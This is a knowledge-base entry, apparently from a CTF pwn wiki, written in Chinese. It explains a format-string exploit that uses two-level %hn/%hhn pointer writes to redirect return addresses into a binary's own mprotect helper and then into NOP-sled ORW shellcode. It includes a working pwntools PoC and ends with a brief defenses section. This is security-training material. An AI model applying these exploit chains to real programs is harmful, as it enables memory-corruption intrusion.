---
id: binary-pwn-format-string-mprotect-helper-return-chain-orw
title: 格式化字符串两级指针改返回地址链：借程序自带 mprotect 助手把固定页变 RWX，再返回到页内 NOP 滑板执行 ORW
type: scenario
domain: binary
path: binary/pwn/format-string
technique: format-string-mprotect-helper-return-chain-orw
tags:
- pwn
- format-string
- mprotect
- rwx
- return-address
- pointer-chain
- orw
- seccomp
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1143
  verified_at: '2026-12-13T10:02:25+08:00'
  notes: 已对照原文 fmt2orw 源码与 exp 核对；两级指针改返回地址链、what 的 mprotect 与滑板入口 0x114514008 均一致；修正 PoC 零值写入为无宽度 %6$hn；原题未复跑
url: /docs/binary/pwn/format-string/binary-pwn-format-string-mprotect-helper-return-chain-orw/
draft: false
kb_aliases:
- 格式化字符串调 mprotect 助手
- 双返回地址改写链
- 固定 RWX 页 ORW
- what/say 返回地址链
- NOP 滑板进入 shellcode
- '%hn/%hhn 两级指针写'
---

## 一句话结论

当程序里存在一个自带 `mprotect(固定页, 0x1000, 7)` 的辅助函数、且有「read 固定页 + printf(buf)」的循环时，可用格式化字符串的两级指针写（`%hn` 写指针值/目标值、`%hhn` 逐字节调整指针低字节）改写函数返回地址链：先把当前函数的 saved RIP 改成该辅助函数、再把辅助函数的返回地址槽写成固定页内的 NOP 滑板入口；循环用 `stop` 退出后，辅助函数把页改成 RWX，返回即落入滑板进入已由 read 放入的 ORW shellcode。

## 原理

- **固定页与助手**：程序把 `0x114514000` 作为 read 缓冲区（可写映射），并提供一个 `what()` 调用 `mprotect(0x114514000, 0x1000, 7)` 把该页变成 RWX；seccomp 白名单放行 `open/read/write/mprotect`，禁 `execve`，因此最终目标是页内 ORW shellcode。
- **返回地址链**：设当前函数 `say` 的栈帧基址为 `rbp`，则 `[rbp+8]` 是它的 saved RIP、`[rbp+0x10]` 是下一帧（`what` 的）返回地址槽。把 `[rbp+8]` 写成 `what` 的低 16 位（同模块高位不变）、`[rbp+0x10]` 写成 `0x114514008`（固定页内 NOP 滑板），`say` 返回后即执行 `what`；`what` 完成 mprotect 返回时弹出 `[rbp+0x10]` 进入滑板，滑入 read 已读入的 shellcode。
- **为什么用 NOP 滑板入口 +8**：read 的 payload 以 `stop\0` 开头再跟 NOP 滑板与 shellcode，`stop` 用于让循环 `strcmp` 命中并退出；返回地址选滑板中段（如 +8）可避开 `stop\0` 与对齐差异，滑板吸收落到 shellcode 前的偏移。
- **两级指针写原语**：格式化字符串的 `%k$hn` 写入的是「第 k 个参数槽保存的地址」所指内存；栈上存在指向当前帧的指针槽时，先用 `%hn` 把 `rbp` 低 16 位写进该槽，再用 `%k$hhn` 只改该指针的低字节，把它逐次拨到 `rbp+0x8`、`rbp+0x10` 等目标位置；随后用 `%hn`/`%hhn` 写入目标字节。一次 `printf` 内可完成多组「拨指针 + 写值」。
- **拼出 0x114514008**：按小端逐字节写 `08 40 | 51 | 14 | 01 10` 后，再用无宽度的 `%6$hn`（输出计数为 0）从偏移 5 起写 0，覆盖 `10` 与高两字节，得到 `08 40 51 14 01 00 00 00`，即 `0x114514008`——利用后一次写入覆盖前一次 `%hn` 的高字节是这类多轮写的常见技巧。
- **为什么成立**：格式化字符串提供任意地址写，返回地址槽可写；程序自带 mprotect 助手省去构造 ROP 调用链，读取与执行都在同一固定页，链路最短。

## 触发条件

- 存在 `printf(用户可控缓冲)` 的格式化字符串漏洞，且漏洞函数在循环中可多轮输入、能承受多轮 `%<n>c` 的大输出量。
- 程序中存在把固定地址页 mprotect 成 RWX（或等价可执行化）的辅助函数，且该函数无副作用或副作用可接受。
- 同一固定页由程序自身的 `read` 写入用户数据，循环可用特定字符串（如 `stop`）退出。
- 能通过 `%p` 泄漏栈地址（rbp）与 PIE 基址；参数槽索引与低字节算术需按目标二进制调试确定。
- seccomp 放行 `mprotect/open/read/write`，禁 `execve`。

## 利用步骤

1. 用 `%6$p-%7$p-%9$p` 一类格式串泄漏 rbp、PIE、libc 地址，算出 `say` 帧的 rbp 与 `what` 的运行时地址。
2. 用 `%hn` 把 `rbp&0xffff` 写入栈上的指针槽，再用 `%k$hhn` 逐字节调整该指针，使其指向 `rbp+0x10`。
3. 依次写入 `0x4008`（`%hn`）、`0x51`、`0x14`（`%hhn`）、`0x1001`（`%hn`）、`0`（`%hn`），拼出 `[rbp+0x10]=0x114514008`。
4. 把指针拨到 `rbp+0x8`，用 `%hn` 写入 `what&0xffff`，把 `say` 的返回地址改成 `what`。
5. 发送以 `stop\0` 开头、后接 NOP 滑板与 ORW shellcode 的 payload，让 read 写入固定页并退出循环；`say` 返回 → `what` mprotect → 返回滑板 → 执行 ORW 读 flag。

## PoC

```python
from pwn import *

io = remote(host, port)
def fmt(p):
    io.sendafter(b"Say something:", (p + "\x00").encode())
    io.recvuntil(b"Shanghai!\n"); return io.recvuntil(b"Shanghai!\n", drop=True)

# 1) 泄露：参数槽按目标二进制实测
leak = str(fmt("%6$p-%7$p-%9$p"), "utf-8").split("-")
rbp   = int(leak[0], 16) - 0x10
pie   = int(leak[1], 16) - elf.sym["main"] - 80
libc.address = int(leak[2], 16) - libc.sym["__libc_start_main"] - 243

# 2) 两级指针写：%11$hn 设置基址指针，%39$hhn 逐字节拨指针
fmt(f"%{rbp & 0xffff}x%11$hn")
for off, val, width in [(0x10, 0x4008, 2), (0x12, 0x51, 1), (0x13, 0x14, 1),
                        (0x14, 0x1001, 2), (0x15, 0, 2)]:
    fmt(f"%{(rbp & 0xff) + off}x%39$hhn")
    conv = "hn" if width == 2 else "hhn"
    # 写 0 不能带宽度（"%0x" 会打印 1 个字符使计数为 1），原文用无宽度 %6$hn 使计数为 0
    fmt(f"%6${conv}" if val == 0 else f"%{val}x%6${conv}")
fmt(f"%{(rbp & 0xff) + 0x8}x%39$hhn")
fmt(f"%{pie + elf.sym['what'] & 0xffff}x%6$hn")

# 3) stop 退出循环，NOP 滑板 + ORW shellcode 已由 read 写入固定页
io.send(flat([b"stop\x00", b"\x90" * 0x10, asm(orw_shellcode)]))
io.interactive()
```

说明：参数槽 6/11/39、偏移 `rbp-0x10`、`main-80`、`__libc_start_main-243` 与 `0x114514008` 均为该样本实测值，换题必须用 gdb 重标定；本机未复跑原题。ORW shellcode 需先自设 `rsp` 到固定页内的安全地址再 `open/read/write`。

## 变体与关联

- 变体：没有现成 mprotect 助手时，用 ROP 或 SROP 调用 mprotect，见 [[binary-pwn-rop-mprotect-bss-rwx-read-shellcode]]。
- 变体：页本来就是 RWX 且允许较长格式串时，可直接用 `%hn` 往页内写 shellcode，见 [[binary-pwn-format-string-hn-rwx-mmap-shellcode-staging]]。
- 关联：[[binary-pwn-format-string-limited-nonstack-loop-condition-byte-rop]]（两级指针 `%hn`+`%hhn` 逐字节写）、[[binary-pwn-format-string-full-protect-hhn-reenter-rop-staging]]（多轮 `%hhn` 改返回地址重入）。
- 边界：参数槽索引、rbp 低字节算术、PIE 高字节一致性都依赖具体二进制与 ASLR 布局；低字节拨动跨 0x100 时需重新计算或爆破。

## 检测与防御

- 不要把用户输入直接作为 printf 格式串；使用 `printf("%s", buf)` 或 `fputs`。
- 避免在程序中保留把固定地址 mprotect 为 RWX 的辅助函数；固定地址映射 + 可执行化会显著缩短攻击链。
- 编译时启用 PIE/Full RELRO/Canary 只是基础，格式化字符串漏洞本身必须从源头消除；seccomp 白名单应同时限制 mprotect。
